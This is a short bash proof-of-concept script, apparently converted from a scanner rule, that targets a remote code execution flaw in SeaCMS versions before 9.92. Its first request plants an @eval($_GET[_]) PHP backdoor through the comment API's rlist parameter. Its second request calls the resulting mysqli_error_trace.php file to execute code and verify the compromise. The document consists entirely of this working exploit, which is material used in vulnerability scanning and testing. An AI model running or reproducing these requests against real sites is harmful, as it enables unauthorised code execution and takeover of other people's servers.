#!/bin/bash
# Converted from pocs\seacms-before-v992-rce.yml

r1="randomLowercase(8)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/comment/api/index.php?gid=1&page=2&rlist[]=*hex/@eval($_GET[_])%3B%3F%3E"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/data/mysqli_error_trace.php?_=printf(md5("$r1"))%3B"
